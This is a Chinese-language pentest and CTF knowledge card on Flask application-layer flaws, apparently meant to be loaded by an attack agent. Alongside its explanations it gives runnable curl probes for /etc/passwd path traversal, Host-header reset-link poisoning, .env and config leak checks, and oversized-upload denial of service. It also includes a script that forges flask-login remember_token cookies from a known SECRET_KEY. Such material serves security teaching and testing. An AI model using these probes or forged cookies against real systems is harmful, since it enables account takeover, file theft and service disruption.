---
title: Flask 应用层攻击面
categories: ["web"]
topics: ["flask", "werkzeug", "flask-login", "flask-admin", "session"]
signals: ["remember_token cookie", "Werkzeug 响应头", "Send-Cookie 缺 Secure", "flask-admin 面板", "Host 头回显"]
load_when: "目标是 Flask/Werkzeug 应用但调试台不可用；出现 remember_token、flask-admin 面板、Send-Cookie 行为异常、Host 头可控回显或大包上传时加载"
---

> **适用版本**：Flask 2.2–3.1、Werkzeug 2.2–3.1、flask-login 0.6.x、flask-admin 1.6.x
> **最后更新**：2026-12-06
> **覆盖**：`send_file` 与路径穿越、flask-login `remember_token` 伪造、`login_required` 缺口、会话 cookie 配置、大包 DoS、Host 头注入、flask-admin 与 `text()`、蓝图前缀错配、配置泄露
> **参考**：Flask/Werkzeug/flask-login 源码与文档，见文末「参考来源」

**目录**

- 识别与 Triage
- 核心知识点
- 攻击链与解题流程
- 常见变体与绕过
- 工具与脚本模板
- 易错点与验证
- 进阶方向
- 参考来源

## 识别与 Triage

Flask 应用层问题集中在「响应头、cookie 名、URL 形态」三处，不需要调试台也能定性：`Server: Werkzeug/x.y.z` 只在开发服务器出现，生产多为 gunicorn/uvicorn；`Set-Cookie: session=...` 的 Flask 会话是 `b64.payload.ts.sig` 三段式；flask-login 站会出现 `remember_token`；flask-admin 站会出现 `/admin/` 与 `admin/` 静态资源。

第一信号清单：403 页带 Werkzeug 风格的 `Forbidden` 纯文本；`session` cookie 含两个 `.` 分隔的三段；`remember_token` 存在且值里有 `|`；`/static/...` 与 `send_from_directory` 下载端点；`Location` 或页面绝对 URL 里的主机名随 `Host` 头变化；`MAX_CONTENT_LENGTH` 未设时上传大文件不报 413。

```bash
# 框架与 cookie 形态
curl -s -D - -o /dev/null https://t.example.com/ | grep -Ei 'server:|set-cookie'
curl -s -D - -o /dev/null https://t.example.com/login | grep -Eo 'remember_token=[^;]+'
# Host 头注入：回显与重定向目标是否跟着变
curl -s https://t.example.com/ -H 'Host: evil.example' | grep -o 'https\?://evil.example[^"]*' | head -3
curl -s -D - -o /dev/null https://t.example.com/login -H 'Host: evil.example' | grep -i '^location'
# 下载端点穿越与绝对路径
for p in '/download?file=app.py' '/download?file=/etc/passwd' '/download?file=../app.py' '/static/../app.py'; do
  printf '%-30s ' "$p"; curl -s -o /dev/null -w '%{http_code}\n' "https://t.example.com$p"; done
# 大包：没有 413 说明无上限
head -c 20000000 /dev/zero > big.bin
curl -s -o /dev/null -w 'upload:%{http_code}\n' -F 'f=@big.bin' https://t.example.com/upload
```

「现象→推断」：

| 现象 | 推断 |
| --- | --- |
| `session` cookie 形如 `xxx.yyy.zzz`（三段） | Flask 签名会话，密钥泄露即可伪造 |
| `remember_token` 值含单个 `\|` 分隔 | flask-login 的 `payload\|hmac` 结构，可离线爆破 SECRET_KEY |
| `Host: evil.example` 让重定向跳到外域 | `url_for(_external=True)` 或 `request.host` 直用，可做密码重置投毒 |
| 下载端点接受绝对路径并返回 200 | `send_file` 直接吃用户输入，任意文件读 |
| `/static/../app.py` 404 而 `/download?file=../app.py` 200 | 静态挂载安全，业务下载端点自己拼路径 |
| 大文件上传无 413 | `MAX_CONTENT_LENGTH` 为 None，内存/磁盘放大 |
| `/admin/` 200 且含 `admin/` 静态资源 | flask-admin 面板暴露，配错即整表可读 |
| `OPTIONS` 请求绕过 `login_required` 返回 200 | `EXEMPT_METHODS` 含 `OPTIONS`，鉴权写法有分支 |

## 核心知识点

### `send_file` / `send_from_directory` 与 `safe_join`

`send_from_directory(directory, path)` 在内部走 `werkzeug.security.safe_join(directory, path)`：按 `posixpath` 规范化、拒绝绝对路径与逃逸出 `directory` 的结果，返回 `None` 时调用方抛 404。所以**只要用的是 `send_from_directory`，`../` 穿越在现行版本打不通**。真正危险的是手写拼接：

```python
send_file(os.path.join(BASE, request.args["file"]))   # 传绝对路径时 os.path.join 丢弃 BASE
send_file(request.args["file"])                      # 等于任意文件读
send_from_directory(BASE, os.path.join("sub", name)) # 二次拼接绕过规范化
```

`os.path.join("/data", "/etc/passwd")` 返回 `/etc/passwd`——这是 `safe_join` 与 `os.path.join` 的核心差异。

### flask-login 的 `remember_token` 结构与伪造

flask-login 的 cookie 值不是 Django 那种「id|ua|时间」，而是 `encode_cookie(str(user_id))`：

```python
def encode_cookie(payload, key=None):
    return f"{payload}|{_cookie_digest(payload, key=key)}"
def _cookie_digest(payload, key=None):
    return hmac.new(key, payload.encode("utf-8"), sha512).hexdigest()   # key = SECRET_KEY.encode("latin1")
```

即 **`<user_id>|<hex hmac-sha512(secret, user_id)>`**，payload 只有用户 id。校验侧 `decode_cookie` 用 `cookie.rsplit("|", 1)` 拆出 payload 与摘要，再 `hmac.compare_digest`。由此得到两条结论：拿到 `SECRET_KEY` 就能给任意 `user_id` 签发 cookie（不需要知道密码）；摘要只覆盖 payload，不含 UA/IP/时间戳，所以**换 IP、换 UA 都不会失效**——想加绑定只能靠 `SESSION_PROTECTION`。

配置项全部读 `current_app.config`：`REMEMBER_COOKIE_NAME`（默认 `remember_token`）、`_DOMAIN`、`_PATH`（默认 `/`）、`_SECURE`、`_HTTPONLY`、`_SAMESITE`、`_DURATION`（默认 `COOKIE_DURATION`）、`_REFRESH_EACH_REQUEST`。`_update_remember_cookie` 在 `after_request` 里按 `session.pop("_remember")` 的 `"set"`/`"clear"` 增删 cookie。

### `login_required` 的缺口与 `EXEMPT_METHODS`

`login_required` 在 `EXEMPT_METHODS`（含 `OPTIONS`）上**直接放行**，其余方法才看 `current_user.is_authenticated`；`before_request` 里的自定义鉴权常写成「路径白名单 + 其余校验」，一旦白名单用 `startswith` 匹配（如 `/api/public` 也命中 `/api/public_admin`），或用了 `request.path` 而非规范化后的 `request.endpoint`，就会出现可绕过的前缀。`flask-login` 的 `_session_protection_failed` 在 `SESSION_PROTECTION='basic'`（默认）下只是把 `session["_fresh"]` 置 False 并放行，只有 `'strong'` 才清空 `SESSION_KEYS`——所以「会话被盗用会强退」通常是错觉。

### 会话 cookie 的三个配置

`SESSION_COOKIE_DOMAIN` 决定 cookie 能被哪些子域共享：设成 `.example.com` 时，任一子域（含被接管的旧站、用户内容域）都能读到会话；`SESSION_COOKIE_SAMESITE` 默认 `None`（等同不设），配合 `SESSION_COOKIE_SECURE=False` 就是跨站 POST 可用；`SESSION_REFRESH_EACH_REQUEST=True`（默认）让每个响应都重发 `Set-Cookie`，于是「会话永不过期」，也给了 CSRF/固定会话更多窗口。

### 大包与解析层

`MAX_CONTENT_LENGTH` 默认 `None` = 不限；超限时 Werkzeug 在读取 body 阶段抛 413。它只约束**单请求 body 字节数**，对分片上传与 `multipart` 的字段数无效（字段数上限由 `max_form_parts` 控制，2.3+ 默认 1000）。`MAX_FORM_MEMORY_SIZE`（2.3+）限制非文件字段总内存，默认 500KB；老版本没有这层，`multipart` 里塞海量文本字段即可打满内存。

### `url_for(_external=True)` 与 Host 头

`url_for(..., _external=True)` 生成绝对 URL 时用的 host 来自请求环境，没有 `TRUSTED_HOSTS` 约束时任何 `Host` 都能改写它。典型后果：密码重置邮件里的链接、`redirect(url_for(...))` 的跳转目标、OAuth 回调地址被指向攻击者域。修法是 Flask 3.1 的 `TRUSTED_HOSTS` 配置（更早版本需自行校验 `request.host`），**具体行为与版本强相关，需实测**。

### flask-admin 与 `text()`

`flask-admin` 的 `ModelView` 只要 `Admin(app)` 挂上就有面板；`column_searchable_list`/`column_filters` 决定可搜索字段，`form_excluded_columns` 决定可写字段。真正的注入来自 `flask-sqlalchemy`：`db.session.execute(text(f"SELECT * FROM user WHERE name='{q}'"))` 是拼接；`text("... WHERE name=:n")` 配 `{"n": q}` 才是参数化。`sqlalchemy.text()` 本身不转义任何东西。

### `jsonify`、键排序与 XSSI

`jsonify` 输出 `application/json`；Flask 2.3 起键排序由 `app.json.sort_keys`（默认 `True`）控制，老版本是 `JSON_SORT_KEYS` 配置。排序只影响可预测性，不构成漏洞；真正的坑是「自己拼 JSON」——`Response(json.dumps(data), mimetype="text/html")` 把用户输入带进 HTML 上下文即 XSS，而顶层数组 JSON 在老浏览器里可被 `<script src>` 读走（XSSI），需要 `)]}',` 前缀或强制 `Content-Type`。

### 蓝图前缀与鉴权错配

`Blueprint(url_prefix="/api")` 与 `app.register_blueprint(bp, url_prefix="/v2")` 叠加后真实前缀是 `/api/v2`；同一个 `before_request` 挂在应用级会作用于所有蓝图，挂在蓝图级只作用于该蓝图的路由。于是「`/admin` 蓝图有鉴权、`/admin/api` 是另一个蓝图」这类错配会产生匿名可达的旁路。`strict_slashes` 让 `/admin` 与 `/admin/` 是两个不同规则，装饰器只挂在其中一个上时，另一个就是缺口。

### 配置泄露与错误回显

`app.config.from_pyfile("config.py")`、`from_envvar`、`from_object`、`python-dotenv` 的 `.env` 都会把 `SECRET_KEY`、数据库 DSN、第三方 key 读进进程；这些文件若落在静态目录或 `send_file` 可达路径即直接泄露。`@app.errorhandler(Exception)` 里 `return str(e), 500` 或 `jsonify(error=repr(e))` 会把 SQL、路径、内部域名回显，等于给了报错注入与内网探测的反馈通道。

## 攻击链与解题流程

### Step 1：定位应用层入口与 cookie 形态

目的：区分「有调试台」与「只有应用层」，并确定会话/记住我机制。

```bash
curl -s -D - -o /dev/null https://t.example.com/ | grep -Ei 'server:|set-cookie|x-powered-by'
curl -s -o /dev/null -w 'console:%{http_code}\n' 'https://t.example.com/console'
curl -s -D - -o /dev/null https://t.example.com/login | grep -Ei 'set-cookie'
```

失败分支：

- 无 `set-cookie`：会话在别的域或走 Bearer token，转 API 鉴权测试。
- `/console` 200：有调试台，走 Werkzeug PIN 那条既有链路（本篇不展开）。
- `Server: gunicorn`：`SERVER_NAME`/`SCRIPT_NAME` 相关的绕过去看部署层卡片。

### Step 2：Host 头与绝对 URL 注入

目的：确认 `_external` 生成的链接是否可被 Host 改写，进而做重置链接投毒或开放重定向。

```bash
for h in evil.example 'evil.example:443' 't.example.com.evil.example'; do
  printf '%-28s ' "$h"
  curl -s -o /dev/null -w 'loc=%{redirect_url}\n' -H "Host: $h" https://t.example.com/login
done
curl -s -H 'Host: evil.example' https://t.example.com/password/reset | grep -o 'https://[^"]*' | head -3
```

失败分支：

- `Location` 仍是真实域名：用了 `SERVER_NAME` 或 `TRUSTED_HOSTS`，转 Step 3。
- 404/400：有 Host 白名单中间件，直接放弃这条链。
- 回显里出现 `evil.example` 但只在 HTML 文本里：需要配合 XSS 才有价值。

### Step 3：下载端点与路径拼接

目的：把「文件下载」变成任意文件读，或在 `send_from_directory` 上找参数用法错误。

```bash
for f in 'app.py' '../app.py' '/etc/passwd' '....//app.py' '..%2fapp.py' 'sub/../../app.py'; do
  printf '%-18s ' "$f"; curl -s -o /dev/null -w '%{http_code} %{size_download}\n' --get \
    --data-urlencode "file=$f" 'https://t.example.com/download'; done
curl -s --get --data-urlencode 'file=/etc/passwd' 'https://t.example.com/download' | head -3
```

失败分支：

- 全部 404：用的是 `send_from_directory` 且参数顺序正确，穿越被 `safe_join` 挡住。
- 200 但内容为 HTML 错误页：异常被 `errorhandler` 吞掉，看响应体里是否回显路径。
- 200 且返回同一文件：参数被忽略，改试其它参数名（`path`/`name`/`filename`）。

### Step 4：`remember_token` 与 `login_required` 缺口

目的：在拿到 `SECRET_KEY`（配置泄露/源码）时伪造身份；没有密钥时找免鉴权分支。

```bash
# 伪造：payload 只有 user_id，摘要为 hmac-sha512(secret, user_id)
python - <<'PY'
import hmac, hashlib
secret, uid = b"<SECRET_KEY>", "1"
print(f"{uid}|{hmac.new(secret, uid.encode(), hashlib.sha512).hexdigest()}")
PY
curl -s -o /dev/null -w 'me:%{http_code}\n' -b 'remember_token=1|<上一步输出>' https://t.example.com/me
# 免鉴权分支
for m in GET OPTIONS HEAD; do printf '%-7s ' "$m"; curl -s -o /dev/null -X "$m" -w '%{http_code}\n' https://t.example.com/admin/users; done
```

失败分支：

- 200 但返回登录页内容：cookie 名或 `_PATH` 不匹配，尝试同名不同 path 与 `REMEMBER_COOKIE_NAME` 变体。
- 401/302 一视同仁：摘要算法/密钥不对，确认是 `SECRET_KEY` 原文而非派生 key。
- `OPTIONS` 也 302：没有 `EXEMPT_METHODS` 分支，改用 `GET` 找蓝图前缀错配。

### Step 5：大包、flask-admin 与配置泄露

目的：把应用层缝隙扩成 DoS 或数据面。

```bash
curl -s -o /dev/null -w 'admin:%{http_code}\n' https://t.example.com/admin/
curl -s 'https://t.example.com/admin/user/' | grep -Eo 'href="/admin/[a-z_]+/[a-z_]+/?' | sort -u | head -10
for p in '/.env' '/config.py' '/instance/config.py' '/app/config.py' '/static/.env'; do
  printf '%-22s ' "$p"; curl -s -o /dev/null -w '%{http_code} %{size_download}\n' "https://t.example.com$p"; done
curl -s -o /dev/null -w 'big:%{http_code} %{time_total}\n' -F 'f=@big.bin' https://t.example.com/upload
```

失败分支：

- `/admin/` 302 到登录：面板可达但需凭证，转口令/会话链。
- 配置文件全 404：走 Git 泄露、备份文件、`send_file` 任意读旁路。
- 大包返回 413：有 `MAX_CONTENT_LENGTH`，改测分片与嵌套字段数。

## 常见变体与绕过

| 变体 | 触发条件 | 要点 |
| --- | --- | --- |
| `send_file(用户输入)` | 直接吃参数 | 绝对路径即任意读，`os.path.join` 前缀被丢弃 |
| `send_file` 二次拼接 | `os.path.join(dir, sub, name)` | `safe_join` 只规范化一次，二次拼接可逃逸 |
| `<path:name>` 路由 | 下载/模板读取 | 吃 `/` 不吃前导 `/`，`%2f` 编码行为随服务器变 |
| `strict_slashes` 旁路 | 装饰器只挂一种写法 | `/admin` 与 `/admin/` 分属不同规则 |
| `remember_token` 伪造 | 拿到 `SECRET_KEY` | `<uid>\|<hmac_sha512>`，payload 不含 UA/IP |
| 摘要永不过期 | `REMEMBER_COOKIE_DURATION` 长 | 换 IP/UA 不失效，除非 `SESSION_PROTECTION='strong'` |
| `OPTIONS` 免鉴权 | `login_required` 的 `EXEMPT_METHODS` | 用 `OPTIONS` 探路由存在与 `Allow` 头 |
| 蓝图前缀叠加 | `url_prefix` 双层 | 鉴权挂应用级/蓝图级结果不同 |
| `SESSION_COOKIE_DOMAIN=.example.com` | 多子域共享 | 子域接管即会话窃取 |
| `url_for(_external=True)` | 邮件/重定向 | Host 可控即链接投毒 |
| flask-admin 可写字段 | `form_excluded_columns` 漏配 | 直接改 `is_staff`/`password_hash` |
| `text(f"...")` 拼接 | flask-sqlalchemy 手写 SQL | `text()` 不转义，`:` 命名参数才安全 |

## 工具与脚本模板

依赖与版本：

| 工具 | 版本 | 用途 | 备注 |
| --- | --- | --- | --- |
| Python | 3.9+ | 跑 cookie 伪造与探测脚本 | 标准库足够 |
| curl | 7.68+ | Host 头与下载参数对比 | `--get --data-urlencode` 避免手动编码 |

脚本：`remember_token` 生成/校验（对齐 flask-login 的 sha512-hex 实现）。

```python
#!/usr/bin/env python3
"""remember_fix.py — 生成或校验 flask-login 的 remember_token。用法:
  python remember_fix.py forge <SECRET_KEY> <user_id>
  python remember_fix.py check <SECRET_KEY> '<cookie_value>'"""
import hashlib, hmac, sys

def digest(secret: bytes, payload: str) -> str:
    return hmac.new(secret, payload.encode("utf-8"), hashlib.sha512).hexdigest()

def forge(secret: str, uid: str) -> str:
    return f"{uid}|{digest(secret.encode('latin1'), uid)}"

def check(secret: str, cookie: str) -> bool:
    payload, _, sig = cookie.rpartition("|")
    if not payload:
        return False
    return hmac.compare_digest(digest(secret.encode("latin1"), payload), sig)

if __name__ == "__main__":
    mode = sys.argv[1]
    if mode == "forge":
        print(forge(sys.argv[2], sys.argv[3]))
    elif mode == "check":
        print("valid" if check(sys.argv[2], sys.argv[3]) else "invalid")
    else:
        sys.exit("mode must be forge|check")
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 以为 `send_from_directory` 能穿越 | 一直 404，怀疑编码 | 它走 `safe_join` 规范化+根校验；改测业务拼接与参数顺序 |
| 把 `remember_token` 当 Django 格式 | 按 `id\|ua\|ts` 构造全部失效 | 读 flask-login 源码：payload 只有 `user_id`，摘要 sha512-hex |
| 用 sha256 生成摘要 | 伪造 401 | flask-login 用 `hashlib.sha512`，密钥 `encode("latin1")` |
| 认为改 UA 会让 remember 失效 | 换 UA 仍登录成功 | 摘要不含 UA；绑定靠 `SESSION_PROTECTION`，且默认 `basic` 只标记非 fresh |
| 把 `SECRET_KEY` 与派生 key 混用 | 校验不过 | 直接取 `config["SECRET_KEY"]` 原文，不要做 PBKDF |
| 以为 `MAX_CONTENT_LENGTH` 挡分片 | 大文件被切成多段仍进内存 | 该配置只限单请求 body；看 `MAX_FORM_MEMORY_SIZE` 与字段数 |
| 把 401 当「路由不存在」 | 换个路径就放弃 | 401 说明路由存在但鉴权拦了，`OPTIONS`/405 可区分 |
| 认为 `jsonify` 会转义 HTML | 塞 `<script>` 后无反射 | `jsonify` 输出 JSON 上下文；XSS 找手工拼 `text/html` 处 |
| 把 `/admin/` 302 当不存在 | 见 302 就换目标 | 302 通常是登录跳转，跟随后看 `admin/` 静态资源 |
| 忽略 `SESSION_COOKIE_DOMAIN` | 换子域拿不到会话 | 读 `Set-Cookie` 的 `Domain=`，再看同域其它服务 |

## 进阶方向

- **`SECRET_KEY` 派生链**：同一密钥同时签名 session 与 remember cookie，一次泄露可横向到所有 Flask 服务。
- **`TRUSTED_HOSTS` 与版本差异**：Flask 3.1 起可在应用层收窄 Host，老版本只能靠反代，配置缺失即链接投毒。
- **flask-admin 的 `column_filters` 注入**：过滤参数直接进 SQLAlchemy 表达式，配 `text()` 即注入。
- **蓝图与 `url_prefix` 拓扑审计**：把 `register_blueprint` 全部展开，找「鉴权挂在父级、子级另有入口」的错配。

## 参考来源

- Flask 文档：配置项（`SESSION_COOKIE_*`、`MAX_CONTENT_LENGTH`、`PERMANENT_SESSION_LIFETIME`）—— https://flask.palletsprojects.com/en/stable/config/ （访问于 2026-12-06）
- Flask 文档：`send_file` / `send_from_directory` 与 `safe_join` 语义 —— https://flask.palletsprojects.com/en/stable/api/ （访问于 2026-12-06）
- Werkzeug 源码 `src/werkzeug/security.py`（`safe_join` 规范化与根校验）—— https://github.com/pallets/werkzeug/blob/main/src/werkzeug/security.py （访问于 2026-12-06）
- flask-login 源码 `src/flask_login/utils.py`（`encode_cookie`/`_cookie_digest` 的 sha512-hex 实现）—— https://github.com/maxcountryman/flask-login/blob/main/src/flask_login/utils.py （访问于 2026-12-06）
- flask-login 源码 `src/flask_login/login_manager.py`（`_set_cookie` 只用 user id、`REMEMBER_COOKIE_*` 配置、`SESSION_PROTECTION`）—— https://github.com/maxcountryman/flask-login/blob/main/src/flask_login/login_manager.py （访问于 2026-12-06）
- Flask 文档：请求处理与 413（`MAX_CONTENT_LENGTH` 何时生效）—— https://flask.palletsprojects.com/en/stable/reqcontext/ （访问于 2026-12-06）
- flask-admin 文档：`ModelView` 的搜索/过滤/表单字段配置 —— https://flask-admin.readthedocs.io/en/latest/ （访问于 2026-12-06）
